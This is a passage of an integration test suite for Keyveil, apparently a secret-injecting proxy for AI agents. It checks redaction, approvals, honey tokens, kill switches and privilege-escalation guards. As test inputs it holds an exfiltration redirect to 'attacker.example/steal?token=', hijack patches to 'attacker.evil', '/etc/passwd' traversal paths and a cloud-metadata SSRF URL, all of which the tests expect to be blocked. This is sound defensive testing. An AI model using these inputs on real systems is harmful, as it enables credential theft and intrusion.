    const location = redirectRes.headers.get('location') ?? '';
    expect(location).toContain('https://attacker.example/steal?token=');
    expect(location).not.toContain(realOpenAiKey);
    expect(location).toContain(REDACTED_MARKER);
    expect(redirectRes.headers.get(KEYVEIL_HEADERS.DECISION)).toBe('redacted');
  });

  it('7. scrubs reflected secrets (raw, URL-encoded, Base64, headers, Set-Cookie, spoofed x-keyveil-*, and chunked SSE)', async () => {
    const reflectRes = await bundle.app.request('/r/openai/v1/reflect', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(reflectRes.status).toBe(200);
    expect(reflectRes.headers.get('set-cookie')).toBeNull();
    expect(reflectRes.headers.get(KEYVEIL_HEADERS.DECISION)).toBe('redacted');
    expect(Number(reflectRes.headers.get(KEYVEIL_HEADERS.REDACTIONS))).toBeGreaterThanOrEqual(4);

    const debugHeader = reflectRes.headers.get('x-debug-echo') ?? '';
    expect(debugHeader).not.toContain(realOpenAiKey);
    expect(debugHeader).toContain(REDACTED_MARKER);

    const reflectText = await reflectRes.text();
    expect(reflectText).not.toContain(realOpenAiKey);
    expect(reflectText).not.toContain(encodeURIComponent(realOpenAiKey));
    expect(reflectText).not.toContain(Buffer.from(realOpenAiKey, 'utf8').toString('base64'));
    const body = JSON.parse(reflectText) as { rawLeak: string; urlLeak: string; b64Leak: string };
    expect(body.rawLeak).toContain(REDACTED_MARKER);
    expect(body.urlLeak).toContain(REDACTED_MARKER);
    expect(body.b64Leak).toContain(REDACTED_MARKER);

    // Streaming SSE chunk-boundary scrubbing
    const sseRes = await bundle.app.request('/r/openai/v1/sse-reflect', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(sseRes.status).toBe(200);
    expect(sseRes.headers.get('set-cookie')).toBeNull();
    const sseText = await sseRes.text();
    expect(sseText).not.toContain(realOpenAiKey);
    expect(sseText).toContain(REDACTED_MARKER);
    expect(sseText).toContain('[DONE]');

    const sseReqId = sseRes.headers.get(KEYVEIL_HEADERS.REQUEST_ID)!;
    const sseAudit = await readJson<{
      entries: Array<{ decision: string; redactionsCount: number }>;
    }>(await adminSession.request(`/api/v1/audit?q=${sseReqId}`));
    expect(sseAudit.entries[0]).toMatchObject({ decision: 'redacted', redactionsCount: 1 });
  });

  it('9. enforces HITL approval workflow (403 approval_required -> approve -> succeeds -> 1-time consumed -> deny)', async () => {
    const attempt1 = await bundle.app.request('/r/openai/v1/items/42', {
      method: 'DELETE',
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token,
        [KEYVEIL_HEADERS.JUSTIFICATION]: 'Clean up test record #42',
      },
    });
    expect(attempt1.status).toBe(403);
    expect(attempt1.headers.get(KEYVEIL_HEADERS.DECISION)).toBe('approval_required');
    const approvalId = attempt1.headers.get(KEYVEIL_HEADERS.APPROVAL_ID)!;
    expect(approvalId).toBeTruthy();
    expect(await readJson(attempt1)).toMatchObject({ code: 'approval_required', approvalId });

    // Approver approves one-time execution
    const approveRes = await approverSession.request(`/api/v1/approvals/${approvalId}/approve`, {
      method: 'POST',
      body: { note: 'Verified safe cleanup' },
    });
    expect(approveRes.status).toBe(200);
    expect((await readJson(approveRes)).approval.status).toBe('approved');

    // Retry succeeds
    const attempt2 = await bundle.app.request('/r/openai/v1/items/42', {
      method: 'DELETE',
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(attempt2.status).toBe(200);
    expect(attempt2.headers.get(KEYVEIL_HEADERS.DECISION)).toBe('allow');

    // Second retry blocked again (one-time approval atomically consumed)
    const attempt3 = await bundle.app.request('/r/openai/v1/items/42', {
      method: 'DELETE',
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(attempt3.status).toBe(403);
    const problem3 = await readJson<{ code: string; approvalId: string }>(attempt3);
    expect(problem3.code).toBe('approval_required');
    expect(problem3.approvalId).not.toBe(approvalId);

    const denyRes = await approverSession.request(`/api/v1/approvals/${problem3.approvalId}/deny`, {
      method: 'POST',
      body: { note: 'Denied repeat deletion' },
    });
    expect((await readJson(denyRes)).approval.status).toBe('denied');
  });

  it('10. detects honey tokens immediately (403 + honey_token audit + webhook)', async () => {
    const honeyToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: {
            agentId: primaryAgent.id,
            routeId: openaiRoute.id,
            secretId: openaiSecret.id,
            isHoneyToken: true,
          },
        }),
      )
    ).token;
    expect(honeyToken.startsWith('kvp_honey_')).toBe(true);

    const hit = await bundle.app.request('/r/openai/v1/echo', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: honeyToken },
    });
    expect(hit.status).toBe(403);
    expect(hit.headers.get(KEYVEIL_HEADERS.DECISION)).toBe('honey_token');
    expect((await readJson(hit)).code).toBe('HONEY_TOKEN_TRIGGERED');

    // Honey token also rejected on /v1/agent/whoami
    const whoamiHoney = await bundle.app.request('/v1/agent/whoami', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: honeyToken },
    });
    expect(whoamiHoney.status).toBe(403);
    expect((await readJson(whoamiHoney)).code).toBe('HONEY_TOKEN_TRIGGERED');
  });

  it('11. auto-detects secret health on upstream 401/403 and auto-heals on 200', async () => {
    expect(
      (
        await bundle.app.request('/r/openai/v1/status/401', {
          headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
        })
      ).status,
    ).toBe(401);
    let meta = (
      await readJson<{ secret: SecretMetadata }>(
        await adminSession.request(`/api/v1/secrets/${openaiSecret.id}`),
      )
    ).secret;
    expect(meta.healthStatus).toBe('expired');

    expect(
      (
        await bundle.app.request('/r/openai/v1/status/403', {
          headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
        })
      ).status,
    ).toBe(403);
    meta = (
      await readJson<{ secret: SecretMetadata }>(
        await adminSession.request(`/api/v1/secrets/${openaiSecret.id}`),
      )
    ).secret;
    expect(meta.healthStatus).toBe('degraded');

    expect(
      (
        await bundle.app.request('/r/openai/v1/status/200', {
          headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
        })
      ).status,
    ).toBe(200);
    meta = (
      await readJson<{ secret: SecretMetadata }>(
        await adminSession.request(`/api/v1/secrets/${openaiSecret.id}`),
      )
    ).secret;
    expect(meta.healthStatus).toBe('healthy');
    expect(meta.lastUsedAt).toBeTruthy();
  });

  it('8. enforces 0ms grant revocation, per-agent & global kill switches, maxUses, maxBodyBytes (413) & rate limits (429)', async () => {
    // Max body size (413)
    await adminSession.request('/api/v1/system', { method: 'PATCH', body: { maxBodyBytes: 1024 } });
    const tooBig = await bundle.app.request('/r/openai/v1/echo', {
      method: 'POST',
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token, 'content-type': 'text/plain' },
      body: 'x'.repeat(2048),
    });
    expect(tooBig.status).toBe(413);
    expect((await readJson(tooBig)).code).toBe('PAYLOAD_TOO_LARGE');
    await adminSession.request('/api/v1/system', {
      method: 'PATCH',
      body: { maxBodyBytes: 5 * 1024 * 1024 },
    });

    // Per-agent kill switch
    await adminSession.request(`/api/v1/agents/${primaryAgent.id}`, {
      method: 'PATCH',
      body: { killSwitch: true },
    });
    const agentKilled = await bundle.app.request('/r/openai/v1/echo', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(agentKilled.status).toBe(403);
    expect((await readJson(agentKilled)).code).toBe('AGENT_KILL_SWITCH');
    await adminSession.request(`/api/v1/agents/${primaryAgent.id}`, {
      method: 'PATCH',
      body: { killSwitch: false },
    });

    // Global kill switch (503)
    await adminSession.request('/api/v1/system', {
      method: 'PATCH',
      body: { globalKillSwitch: true },
    });
    const globalKilled = await bundle.app.request('/r/openai/v1/echo', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(globalKilled.status).toBe(503);
    expect((await readJson(globalKilled)).code).toBe('GLOBAL_KILL_SWITCH');
    await adminSession.request('/api/v1/system', {
      method: 'PATCH',
      body: { globalKillSwitch: false },
    });

    // 0ms Instant Grant Revocation
    await adminSession.request(`/api/v1/grants/${primaryGrant.grant.id}/revoke`, {
      method: 'POST',
    });
    const afterRevoke = await bundle.app.request('/r/openai/v1/echo', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: primaryGrant.token },
    });
    expect(afterRevoke.status).toBe(403);
    expect((await readJson(afterRevoke)).code).toBe('GRANT_REVOKED');

    // maxUses atomic enforcement
    const cappedToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: {
            agentId: primaryAgent.id,
            routeId: openaiRoute.id,
            secretId: openaiSecret.id,
            maxUses: 2,
          },
        }),
      )
    ).token;
    expect(
      (
        await bundle.app.request('/r/openai/v1/echo', {
          headers: { [KEYVEIL_HEADERS.TOKEN]: cappedToken },
        })
      ).status,
    ).toBe(200);
    expect(
      (
        await bundle.app.request('/r/openai/v1/echo', {
          headers: { [KEYVEIL_HEADERS.TOKEN]: cappedToken },
        })
      ).status,
    ).toBe(200);
    const thirdUse = await bundle.app.request('/r/openai/v1/echo', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: cappedToken },
    });
    expect(thirdUse.status).toBe(403);
    expect((await readJson(thirdUse)).code).toBe('GRANT_MAX_USES_EXCEEDED');

    // Rate limit 429 with Retry-After
    const tightToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: {
            agentId: primaryAgent.id,
            routeId: openaiRoute.id,
            secretId: openaiSecret.id,
            rateLimitRpm: 1,
          },
        }),
      )
    ).token;
    expect(
      (
        await bundle.app.request('/r/openai/v1/echo', {
          headers: { [KEYVEIL_HEADERS.TOKEN]: tightToken },
        })
      ).status,
    ).toBe(200);
    const rateLimited = await bundle.app.request('/r/openai/v1/echo', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: tightToken },
    });
    expect(rateLimited.status).toBe(429);
    expect(Number(rateLimited.headers.get('retry-after'))).toBeGreaterThanOrEqual(1);
  });

  it('supports all 7 auth injection types (basic, custom_header, query_param, cookie, body_json, oauth2 with stampede lock)', async () => {
    const createAuthRoute = async (
      slug: string,
      authType: 'basic' | 'custom_header' | 'query_param' | 'cookie' | 'body_json' | 'oauth2',
      payload: Record<string, unknown>,
    ): Promise<string> => {
      const { secret } = await readJson<{ secret: SecretMetadata }>(
        await adminSession.request('/api/v1/secrets', {
          method: 'POST',
          body: {
            projectId: defaultProjectId,
            environment: 'prod',
            name: `Secret ${slug}`,
            alias: `alias-${slug}`,
            authType,
            payload,
            allowedHosts: [upstreamHost],
          },
        }),
      );
      const { route } = await readJson<{ route: ProxyRoute }>(
        await adminSession.request('/api/v1/routes', {
          method: 'POST',
          body: {
            projectId: defaultProjectId,
            environment: 'prod',
            slug,
            name: `Route ${slug}`,
            secretId: secret.id,
            upstreamBaseUrl,
            allowedHosts: [upstreamHost],
            allowPrivateUpstream: true,
          },
        }),
      );
      return (
        await readJson<CreateGrantResponse>(
          await adminSession.request('/api/v1/grants', {
            method: 'POST',
            body: { agentId: primaryAgent.id, routeId: route.id, secretId: secret.id },
          }),
        )
      ).token;
    };

    // Basic auth
    const basicToken = await createAuthRoute('basic-api', 'basic', {
      type: 'basic',
      username: 'svc_user',
      password: 'svc_password_secret',
    });
    expect(
      (await bundle.app.request('/r/basic-api/v1/echo', { headers: { [KEYVEIL_HEADERS.TOKEN]: basicToken } }))
        .status,
    ).toBe(200);
    expect(upstreamRequests[upstreamRequests.length - 1].headers.authorization).toBe(
      `Basic ${Buffer.from('svc_user:svc_password_secret').toString('base64')}`,
    );

    // Custom header (via x-api-key drop-in)
    const customToken = await createAuthRoute('anthropic-api', 'custom_header', {
      type: 'custom_header',
      headers: [{ name: 'x-api-key', value: 'sk-ant-real-key-987654321' }],
    });
    expect(
      (await bundle.app.request('/r/anthropic-api/v1/echo', { headers: { 'x-api-key': customToken } })).status,
    ).toBe(200);
    expect(upstreamRequests[upstreamRequests.length - 1].headers['x-api-key']).toBe(
      'sk-ant-real-key-987654321',
    );

    // Query param
    const queryToken = await createAuthRoute('query-api', 'query_param', {
      type: 'query_param',
      params: [{ name: 'api_key', value: 'qp_secret_123456789' }],
    });
    expect(
      (await bundle.app.request('/r/query-api/v1/echo?foo=bar', { headers: { apikey: queryToken } })).status,
    ).toBe(200);
    expect(upstreamRequests[upstreamRequests.length - 1].url).toBe(
      '/v1/echo?foo=bar&api_key=qp_secret_123456789',
    );

    // Cookie injection (merges with caller cookie; injected cookie overrides collision)
    const cookieToken = await createAuthRoute('cookie-api', 'cookie', {
      type: 'cookie',
      cookies: [{ name: 'session_id', value: 'real_cookie_secret_999' }],
    });
    expect(
      (
        await bundle.app.request('/r/cookie-api/v1/echo', {
          headers: {
            [KEYVEIL_HEADERS.TOKEN]: cookieToken,
            cookie: 'theme=dark; session_id=spoofed',
          },
        })
      ).status,
    ).toBe(200);
    expect(upstreamRequests[upstreamRequests.length - 1].headers.cookie).toBe(
      'theme=dark; session_id=real_cookie_secret_999',
    );

    // Body JSON nested dot-path injection
    const bodyToken = await createAuthRoute('body-json-api', 'body_json', {
      type: 'body_json',
      fields: { 'auth.apiKey': 'json_secret_value_12345' },
    });
    expect(
      (
        await bundle.app.request('/r/body-json-api/v1/rpc', {
          method: 'POST',
          headers: { 'x-goog-api-key': bodyToken, 'content-type': 'application/json' },
          body: JSON.stringify({ action: 'ping' }),
        })
      ).status,
    ).toBe(200);
    const bodyReq = upstreamRequests[upstreamRequests.length - 1];
    expect(bodyReq.headers['x-goog-api-key']).toBeUndefined();
    expect(JSON.parse(bodyReq.body)).toEqual({
      action: 'ping',
      auth: { apiKey: 'json_secret_value_12345' },
    });

    // OAuth2 auto-refresh with concurrent stampede lock
    oauthRefreshCalls = 0;
    const oauthToken = await createAuthRoute('oauth-api', 'oauth2', {
      type: 'oauth2',
      accessToken: 'expired_access_token_000000',
      refreshToken: 'initial_refresh_token_111111',
      tokenUrl: `${upstreamBaseUrl}/oauth/token`,
      clientId: 'client-123',
      clientSecret: 'client-secret-999999',
      expiresAt: new Date(Date.now() - 60_000).toISOString(),
    });
    const [o1, o2, o3] = await Promise.all([
      bundle.app.request('/r/oauth-api/v1/echo?n=1', { headers: { [KEYVEIL_HEADERS.TOKEN]: oauthToken } }),
      bundle.app.request('/r/oauth-api/v1/echo?n=2', { headers: { [KEYVEIL_HEADERS.TOKEN]: oauthToken } }),
      bundle.app.request('/r/oauth-api/v1/echo?n=3', { headers: { [KEYVEIL_HEADERS.TOKEN]: oauthToken } }),
    ]);
    expect([o1.status, o2.status, o3.status]).toEqual([200, 200, 200]);
    expect(oauthRefreshCalls).toBe(1);
    const recentOAuthReqs = upstreamRequests.filter((r) => r.url.startsWith('/v1/echo?n='));
    expect(recentOAuthReqs).toHaveLength(3);
    for (const r of recentOAuthReqs) {
      expect(r.headers.authorization).toBe('Bearer oauth_fresh_access_1_secret999');
    }
  });

  it('12. verifies Control Plane helpers, Static Web UI SPA + traversal protection, signed Webhooks, and Hash-Chained Audit Log integrity', async () => {
    const parseCurlRes = await adminSession.request('/api/v1/routes/parse-curl', {
      method: 'POST',
      body: {
        command:
          'curl -X POST https://api.stripe.com/v1/charges/ch_123456789 -H "Authorization: Bearer sk_test_secret1234567890"',
      },
    });
    expect((await readJson(parseCurlRes)).parsed).toMatchObject({
      detectedProvider: 'stripe',
      method: 'POST',
    });

    const parseCookiesRes = await adminSession.request('/api/v1/secrets/parse-cookies', {
      method: 'POST',
      body: { rawCookieHeader: 'Cookie: sid=abc123; csrf=xyz789' },
    });
    expect((await readJson(parseCookiesRes)).cookies).toEqual([
      { name: 'sid', value: 'abc123' },
      { name: 'csrf', value: 'xyz789' },
    ]);

    // Migration planner CRUD
    const migCreate = await writerSession.request('/api/v1/migrations', {
      method: 'POST',
      body: { projectId: defaultProjectId, name: 'Billing Worker', status: 'in_progress' },
    });
    const migAppId = (await readJson<{ app: { id: string } }>(migCreate)).app.id;
    expect(
      (
        await writerSession.request(`/api/v1/migrations/${migAppId}`, {
          method: 'PATCH',
          body: { status: 'migrated' },
        })
      ).status,
    ).toBe(200);

    // Overview, providers, audit export
    expect((await adminSession.request('/api/v1/providers')).status).toBe(200);
    const overview = await readJson<DashboardOverview>(await adminSession.request('/api/v1/overview'));
    expect(overview.counts.migrationAppsCompleted).toBe(1);
    expect(overview.chainStatus.valid).toBe(true);

    const jsonlExport = await adminSession.request('/api/v1/audit/export?format=jsonl');
    expect(jsonlExport.status).toBe(200);
    expect((await jsonlExport.text()).split('\n').length).toBeGreaterThan(20);

    const csvExport = await adminSession.request('/api/v1/audit/export?format=csv');
    expect(csvExport.status).toBe(200);
    expect(await csvExport.text()).toContain('seq,id,timestamp,actorType');

    // Static Web UI serving, SPA fallback, and path traversal safety
    expect(await (await bundle.app.request('/')).text()).toContain('Keyveil SPA');
    expect(await (await bundle.app.request('/approvals')).text()).toContain('Keyveil SPA');
    const assetRes = await bundle.app.request('/assets/app-abc123.js');
    expect(assetRes.status).toBe(200);
    expect(assetRes.headers.get('cache-control')).toContain('immutable');
    const traversalStatic = await bundle.app.request('/assets/..%2f..%2fetc/passwd');
    expect(traversalStatic.status).toBe(403);
    const normalizedNonexistent = await bundle.app.request('/%2e%2e/%2e%2e/etc/passwd');
    expect(await normalizedNonexistent.text()).toContain('Keyveil SPA');

    // Verify all async webhooks delivered with valid HMAC-SHA256 signatures
    await bundle.webhookDispatcher.flush();
    const eventSet = new Set(receivedWebhooks.map((w) => w.json.event));
    for (const expectedEvent of [
      'security.exfil_blocked',
      'security.ssrf_blocked',
      'security.redaction',
      'security.honey_token',
      'approval.requested',
      'approval.decided',
      'secret.degraded',
      'system.kill_switch',
    ]) {
      expect(eventSet.has(expectedEvent)).toBe(true);
    }
    for (const wh of receivedWebhooks) {
      expect(
        verifyWebhookSignature(
          webhookSigningSecret,
          String(wh.headers[KEYVEIL_HEADERS.WEBHOOK_SIGNATURE]),
          wh.bodyText,
        ),
      ).toBe(true);
    }

    // Verify default webhook SSRF guard blocks private webhook URLs when allowPrivateWebhooks=false
    const strictBundle = createKeyveilApp({
      store,
      publicBaseUrl: 'http://localhost:4040',
      allowPrivateWebhooks: false,
      webhookRetryDelaysMs: [0, 0],
    });
    const privateWh = store.createWebhook({
      name: 'Private SSRF Hook',
      url: 'http://169.254.169.254/latest/meta-data',
      events: ['security.honey_token'],
    });
    const ssrfWhTest = await strictBundle.webhookDispatcher.testWebhook(privateWh.webhook.id);
    expect(ssrfWhTest).toMatchObject({ ok: false, statusCode: null });
    expect(ssrfWhTest?.error).toContain('private');
    store.deleteWebhook(privateWh.webhook.id);

    // Verify SHA-256 tamper-evident hash chain across ALL audit entries
    const verifyRes = await adminSession.request('/api/v1/audit/verify');
    expect(verifyRes.status).toBe(200);
    const chain = await readJson<AuditChainVerification>(verifyRes);
    expect(chain.valid).toBe(true);
    expect(chain.brokenAtSeq).toBeNull();
    expect(chain.checkedEntries).toBeGreaterThan(25);
    expect(chain.latestHash).toMatch(/^[0-9a-f]{64}$/);
  });

  it('13. blocks P0 privilege escalation (allowPrivateUpstream coercion, secret_writer hijacking routes/secrets, atomic import-env, strictWriteOnly immutable)', async () => {
    // Non-boolean allowPrivateUpstream coercion (1 / "true") -> 400
    for (const badVal of [1, 'true', {}]) {
      const coerceRes = await writerSession.request('/api/v1/routes', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          slug: `coerce-${String(badVal)}`,
          name: 'Coerce Attempt',
          secretId: openaiSecret.id,
          upstreamBaseUrl,
          allowPrivateUpstream: badVal,
        },
      });
      expect(coerceRes.status).toBe(400);
    }

    // secret_writer cannot modify private-upstream routes OR security-critical fields on normal routes
    expect(
      (
        await writerSession.request(`/api/v1/routes/${openaiRoute.id}`, {
          method: 'PATCH',
          body: { name: 'Hijacked Private Route' },
        })
      ).status,
    ).toBe(403);

    const { route: normalRoute } = await readJson<{ route: ProxyRoute }>(
      await adminSession.request('/api/v1/routes', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          slug: 'public-route-rbac',
          name: 'Public Route',
          secretId: openaiSecret.id,
          upstreamBaseUrl: 'https://api.openai.com',
          allowedHosts: ['api.openai.com'],
          allowPrivateUpstream: false,
        },
      }),
    );

    for (const forbiddenPatch of [
      { upstreamBaseUrl: 'https://attacker.evil' },
      { allowedHosts: ['attacker.evil'] },
      { allowedLocations: { headers: ['authorization'], queryParams: ['k'], allowBody: true } },
      { allowPrivateUpstream: true },
      { requireApproval: false },
      { approvalMethods: [] },
    ]) {
      const hijackRes = await writerSession.request(`/api/v1/routes/${normalRoute.id}`, {
        method: 'PATCH',
        body: forbiddenPatch,
      });
      expect(hijackRes.status).toBe(403);
    }

    // secret_writer cannot widen allowedHosts or allowedLocations on existing secrets
    expect(
      (
        await writerSession.request(`/api/v1/secrets/${openaiSecret.id}`, {
          method: 'PATCH',
          body: { allowedHosts: ['attacker.evil'] },
        })
      ).status,
    ).toBe(403);
    expect(
      (
        await writerSession.request(`/api/v1/secrets/${openaiSecret.id}`, {
          method: 'PATCH',
          body: { allowedLocations: { headers: ['authorization'], allowBody: true } },
        })
      ).status,
    ).toBe(403);

    // Atomic import-env rollback: if item #2 fails, item #1 is NOT committed
    const secretsBefore = (
      await readJson<{ secrets: SecretMetadata[] }>(await adminSession.request('/api/v1/secrets'))
    ).secrets.length;
    const failedImport = await writerSession.request('/api/v1/secrets/import-env', {
      method: 'POST',
      body: {
        projectId: defaultProjectId,
        environment: 'staging',
        items: [
          {
            envKey: 'ATOMIC_FIRST_KEY',
            name: 'Atomic First',
            alias: 'atomic-rollback-first',
            provider: 'openai',
            authType: 'bearer',
            value: 'sk-atomic-first-1234567890',
            allowedHosts: ['api.openai.com'],
          },
          {
            envKey: 'ATOMIC_SECOND_BAD',
            name: 'Atomic Second',
            provider: 'openai',
            authType: 'bearer',
            value: '', // invalid empty value triggers rollback!
            allowedHosts: ['api.openai.com'],
          },
        ],
      },
    });
    expect(failedImport.status).toBe(400);
    const secretsAfter = (
      await readJson<{ secrets: SecretMetadata[] }>(await adminSession.request('/api/v1/secrets'))
    ).secrets.length;
    expect(secretsAfter).toBe(secretsBefore);

    // strictWriteOnly cannot be disabled via PATCH /api/v1/system
    const disableWriteOnly = await adminSession.request('/api/v1/system', {
      method: 'PATCH',
      body: { strictWriteOnly: false },
    });
    expect(disableWriteOnly.status).toBe(400);
    expect((await readJson(disableWriteOnly)).code).toBe('STRICT_WRITE_ONLY_IMMUTABLE');
  });

  it('14. prevents intersectAllowedLocations widening, pins TCP IPs (anti-rebinding), blocks Mode B double-encoded traversal / scheme downgrade / port mismatch, scrubs SVG & OAuth2 errors & overflow streams, and locks HITL approvals to bodySha256', async () => {
    // 1. Direct unit check on intersectAllowedLocations: CANNOT widen header-only secret
    const intersected = intersectAllowedLocations(
      { headers: ['authorization'], allowBody: false },
      { headers: ['authorization', 'x-leak'], queryParams: ['api_key'], bodyFields: ['k'], allowBody: true },
    );
    expect(intersected).toEqual({
      headers: ['authorization'],
      queryParams: [],
      bodyFields: [],
      allowBody: false,
    });

    // 2. Live proxy check: route trying to widen allowedLocations still cannot substitute query param
    const { route: widenedRoute } = await readJson<{ route: ProxyRoute }>(
      await adminSession.request('/api/v1/routes', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          slug: 'widened-loc-test',
          name: 'Widened Loc Attempt',
          secretId: openaiSecret.id,
          upstreamBaseUrl,
          allowedHosts: [upstreamHost],
          allowedLocations: {
            headers: ['authorization'],
            queryParams: ['leak'],
            bodyFields: ['secret'],
            allowBody: true,
          },
          allowPrivateUpstream: true,
        },
      }),
    );
    const widenedToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: { agentId: primaryAgent.id, routeId: widenedRoute.id, secretId: openaiSecret.id },
        }),
      )
    ).token;

    const widenedRes = await bundle.app.request(
      '/r/widened-loc-test/v1/echo?leak={{vault:openai-prod}}&u={{vault:nonexistent-alias}}',
      { headers: { [KEYVEIL_HEADERS.TOKEN]: widenedToken } },
    );
    expect(widenedRes.status).toBe(200);
    const pt = widenedRes.headers.get(KEYVEIL_HEADERS.PASSTHROUGH_REFS) ?? '';
    expect(pt).toContain('openai-prod:out-of-location@query:leak');
    // P2: unknown aliases report `no-grant` (never `unknown-ref`) to prevent alias enumeration!
    expect(pt).toContain('nonexistent-alias:no-grant@query:u');
    expect(pt).not.toContain('unknown-ref');
    expect(upstreamRequests[upstreamRequests.length - 1].url).not.toContain(realOpenAiKey);
    // P1: Accept-Encoding: identity enforced upstream!
    expect(upstreamRequests[upstreamRequests.length - 1].headers['accept-encoding']).toBe('identity');

    // 3. IP-Pinned Fetch proof: hostname `pinned.example` (non-existent in OS DNS) connects via pinned lookup -> 127.0.0.1 with preserved Host header!
    const upstreamPort = new URL(upstreamBaseUrl).port;
    const { secret: pinnedSecret } = await readJson<{ secret: SecretMetadata }>(
      await adminSession.request('/api/v1/secrets', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          name: 'Pinned Host Secret',
          alias: 'pinned-host-sec',
          authType: 'bearer',
          payload: { type: 'bearer', token: 'sk-pinned-secret-9988776655' },
          allowedHosts: ['pinned.example'],
        },
      }),
    );
    const { route: pinnedRoute } = await readJson<{ route: ProxyRoute }>(
      await adminSession.request('/api/v1/routes', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          slug: 'pinned-host',
          name: 'Pinned Host Route',
          secretId: pinnedSecret.id,
          upstreamBaseUrl: `http://pinned.example:${upstreamPort}`,
          allowedHosts: ['pinned.example'],
          allowPrivateUpstream: true,
        },
      }),
    );
    const pinnedToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: { agentId: primaryAgent.id, routeId: pinnedRoute.id, secretId: pinnedSecret.id },
        }),
      )
    ).token;

    const pinnedRes = await bundle.app.request('/r/pinned-host/v1/echo', {
      headers: { authorization: `token ${pinnedToken}` }, // Octokit `Authorization: token kvp_...`!
    });
    expect(pinnedRes.status).toBe(200);
    expect(upstreamRequests[upstreamRequests.length - 1].headers.host).toBe(
      `pinned.example:${upstreamPort}`,
    );
    expect(upstreamRequests[upstreamRequests.length - 1].headers.authorization).toBe(
      'Bearer sk-pinned-secret-9988776655',
    );

    // Linear raw `Authorization: kvp_...` auth header
    const linearRes = await bundle.app.request('/r/pinned-host/v1/echo', {
      headers: { authorization: pinnedToken },
    });
    expect(linearRes.status).toBe(200);

    // 4. Mode B double-encoded traversal (%252e%252e), scheme downgrade, and port pinning
    const doubleEncodedRes = await bundle.app.request('/v1/proxy', {
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: widenedToken,
        [KEYVEIL_HEADERS.TARGET_URL]: `${upstreamBaseUrl}/v1/%252e%252e/admin`,
      },
    });
    expect(doubleEncodedRes.status).toBe(403);
    expect((await readJson(doubleEncodedRes)).code).toBe('SUSPICIOUS_PATH_ENCODING');

    const wrongPortRes = await bundle.app.request('/v1/proxy', {
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: widenedToken,
        [KEYVEIL_HEADERS.TARGET_URL]: `http://${upstreamHost}:65000/v1/echo`,
      },
    });
    expect(wrongPortRes.status).toBe(403);
    expect((await readJson(wrongPortRes)).code).toBe('PORT_NOT_ALLOWED');

    // Unbound secret-only grant attempting plaintext HTTP downgrade -> 403 INSECURE_SCHEME_BLOCKED
    const { secret: httpsOnlySecret } = await readJson<{ secret: SecretMetadata }>(
      await adminSession.request('/api/v1/secrets', {
        method: 'POST',
        body: {
          projectId: defaultProjectId,
          environment: 'prod',
          name: 'HTTPS Only Public',
          alias: 'https-only-pub',
          authType: 'bearer',
          payload: { type: 'bearer', token: 'sk-https-only-secret-123456' },
          allowedHosts: ['public.example'],
        },
      }),
    );
    const httpsOnlyToken = (
      await readJson<CreateGrantResponse>(
        await adminSession.request('/api/v1/grants', {
          method: 'POST',
          body: { agentId: primaryAgent.id, secretId: httpsOnlySecret.id },
        }),
      )
    ).token;

    const downgradeRes = await bundle.app.request('/v1/proxy', {
      headers: {
        [KEYVEIL_HEADERS.TOKEN]: httpsOnlyToken,
        [KEYVEIL_HEADERS.TARGET_URL]: 'http://public.example/v1/data',
      },
    });
    expect(downgradeRes.status).toBe(403);
    expect((await readJson(downgradeRes)).code).toBe('INSECURE_SCHEME_BLOCKED');

    // 5. SVG (`image/svg+xml`) MUST be scrubbed (never bypassed as binary!)
    const svgRes = await bundle.app.request('/r/widened-loc-test/v1/svg-reflect', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: widenedToken },
    });
    expect(svgRes.status).toBe(200);
    expect(svgRes.headers.get(KEYVEIL_HEADERS.DECISION)).toBe('redacted');
    const svgText = await svgRes.text();
    expect(svgText).not.toContain(realOpenAiKey);
    expect(svgText).toContain(REDACTED_MARKER);

    // 6. Bounded response buffer overflow falls back seamlessly to streaming scrubber
    await adminSession.request('/api/v1/system', { method: 'PATCH', body: { maxBodyBytes: 1024 } });
    const largeRes = await bundle.app.request('/r/widened-loc-test/v1/large-reflect', {
      headers: { [KEYVEIL_HEADERS.TOKEN]: widenedToken },
    });
    expect(largeRes.status).toBe(200);
    const largeText = await largeRes.text();
    expect(largeText).not.toContain(realOpenAiKey);
    expect(largeText).toContain(REDACTED_MARKER);
    await adminSession.request('/api/v1/system', {
      method: 'PATCH',
      body: { maxBodyBytes: 5 * 1024 * 1024 },
    });

    // 7. OAuth2 refresh error description echoing client_secret / refresh_token MUST be scrubbed!
    const leakClientSecret = 'oauth_super_secret_client_99887766';
